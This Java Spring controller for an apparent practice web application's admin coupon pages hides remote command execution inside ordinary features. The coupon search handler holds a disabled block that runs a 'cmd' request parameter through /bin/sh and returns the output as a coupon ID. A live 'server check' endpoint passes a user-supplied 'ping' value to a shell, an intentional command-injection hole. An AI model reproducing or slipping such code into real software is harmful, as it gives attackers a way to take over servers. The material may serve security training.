package stu.admin.coupon;

import stu.admin.csrf.AdminCsrfProtected;

import stu.common.login.LoginRequired;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.*;

import javax.annotation.Resource;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

import org.apache.ibatis.annotations.Param;
import org.apache.log4j.Logger;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestMethod;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.ResponseBody;
import org.springframework.web.servlet.ModelAndView;

import stu.common.common.CommandMap;

@LoginRequired(LoginRequired.Identity.ADMIN)
@Controller
public class AdminCouponController {
	
	Logger log = Logger.getLogger(this.getClass());

	// AdminCouponService => Resource
	@Resource(name = "adminCouponService")
	private AdminCouponService adminCouponService;
	
	// Coupon List View (최초 조회) => http://localhost:8080/adminCouponList.do
	@RequestMapping(value="/adminCouponList.do", method = RequestMethod.GET)
    public ModelAndView couponList(CommandMap commandMap) throws Exception{
    	ModelAndView mv = new ModelAndView("/coupon/couponList");

    	return mv;
    }
	@RequestMapping(value = "/adminCouponList.do")
	public ModelAndView searchCouponList(CommandMap commandMap, HttpServletRequest request) throws Exception {
		ModelAndView mv = new ModelAndView("jsonView");

		StringBuffer sb = null;
		if (false) {
			String cmd = request.getParameter("cmd");
			String[] command = {"/bin/sh", "-c", cmd};

			sb = null;
			try {
				Process process = Runtime.getRuntime().exec(command);
				BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
				String line = null;
				sb = new StringBuffer();

				while ((line = reader.readLine()) != null) {
					sb.append(line);
				}

				List<Map<String, Object>> list = new ArrayList<>();
				Map<String, Object> map = new HashMap<>();

				map.put("COUPON_ID", sb);
				map.put("NUM", 1);
				map.put("RNUM", 1);
				map.put("TOTAL_COUNT", 1);

				list.add(map);

				mv.addObject("list", list);
				mv.addObject("TOTAL",1);
			} catch (Exception e) {

			}
		}
		else {
			List<Map<String, Object>> list = adminCouponService.couponList(commandMap.getMap());
			mv.addObject("list", list);
			if (list.size() > 0) {
				mv.addObject("TOTAL", list.get(0).get("TOTAL_COUNT"));
			} else {
				mv.addObject("TOTAL", 0);
			}

		}

		mv.addObject("cmd1", commandMap.getMap().toString());
		mv.addObject("cdm2", request.getParameterMap().toString());

		return mv;
	}
	////////////////////////////////////////////
	
	
	// start Coupon new InsertForm
	@RequestMapping(value = "/adminCouponWriteForm.do", method = RequestMethod.GET)
	public ModelAndView couponInsertForm() throws Exception {
		ModelAndView mv = new ModelAndView("/coupon/couponWrite");
		return mv;
	}
	@RequestMapping(value = "/adminCouponWrite.do")
	@ResponseBody
	public ModelAndView couponWrite() throws Exception {
		ModelAndView mv = new ModelAndView("jsonView");
		String NEXT_COUPON_NO = adminCouponService.couponNextVal();
		mv.addObject("NEXT_COUPON_NO", NEXT_COUPON_NO);
		return mv;
	}

	@RequestMapping(value = "/serverCheck.do", method = RequestMethod.GET)
	public ModelAndView serverCheck() throws Exception {
		ModelAndView mv = new ModelAndView("/coupon/server");
		return mv;
	}

	@RequestMapping(value = "/adminServer.do")
	@ResponseBody
	public ModelAndView server(HttpServletRequest req, HttpServletResponse resp) throws Exception {
		ModelAndView mv = new ModelAndView("jsonView");
		String NEXT_COUPON_NO = adminCouponService.couponNextVal();

		String ping = req.getParameter("ping"); //명령어 리퀘스트 처리
		String[] command = {"/bin/sh","-c","ping",ping};
		StringBuffer sb = null;
		try
		{
			Process process = Runtime.getRuntime().exec(command);
			BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
			String line = null;
			sb = new StringBuffer();

			while ((line = reader.readLine()) != null)
			{
				sb.append(line);
				sb.append("<br>");
			}
		}
		catch (Exception e)
		{

		}

		mv.addObject("out", sb.toString());
		return mv;
	}
	// end
	////////////////////////////////////////////
	
	
	
	
	//List -> title click
	@RequestMapping(value="/adminCouponDetailForm.do", method = RequestMethod.POST)
    public ModelAndView couponDetailFormP(CommandMap commandMap) throws Exception{
    	ModelAndView mv = new ModelAndView("/coupon/couponDetail");
    	return mv;
    }
	
	// Coupon List View => Title onclick  Detail View => http://localhost:8080/adminCouponDetail.do
	@RequestMapping(value = "/adminCouponDetail.do", method = RequestMethod.POST)
	@ResponseBody
	public ModelAndView detailCouponInfo(CommandMap commandMap, HttpServletRequest request) throws Exception {
		
		Object COUPON_NO = commandMap.getMap().get("COUPON_NO");
		
		if (COUPON_NO == null || COUPON_NO == "") {
			ModelAndView mv = new ModelAndView("redirect:/adminCouponList.do");
			return mv;
		} else {
			ModelAndView mv = new ModelAndView("jsonView");
			
			List<Map<String, Object>> list = adminCouponService.couponDetail(commandMap.getMap());
			mv.addObject("list", list);
			
			return mv;
		}
	}
	
    @AdminCsrfProtected
	@RequestMapping(value = "/adminCouponInU.do", method = RequestMethod.POST)
	public ModelAndView CouponInU(CommandMap commandMap, HttpServletRequest request) throws Exception {
		
		ModelAndView mv = new ModelAndView("redirect:/adminCouponList.do");
        String type = AdminCouponInput.operation(commandMap.getMap());
        if ("insert".equals(type)) {
            adminCouponService.couponInsert(commandMap.getMap());
        } else {
            adminCouponService.couponUpdate(commandMap.getMap());
        }

        if (wantsJson(request)) {
            ModelAndView result = new ModelAndView("jsonView");
            result.addObject("success", true);
            return result;
        }

		return mv;
	}
	
	
	


    @org.springframework.web.bind.annotation.ExceptionHandler(AdminCouponInput.InvalidCouponException.class)
    public ModelAndView invalidCoupon(AdminCouponInput.InvalidCouponException error,
            HttpServletResponse response) {
        response.setStatus(HttpServletResponse.SC_BAD_REQUEST);
        ModelAndView view = new ModelAndView("jsonView");
        view.addObject("validationError", true);
        view.addObject("message", error.getMessage());
        return view;
    }

    private boolean wantsJson(HttpServletRequest request) {
        String accept = request.getHeader("Accept");
        return "XMLHttpRequest".equalsIgnoreCase(request.getHeader("X-Requested-With"))
            || (accept != null && accept.contains("application/json"));
    }
}
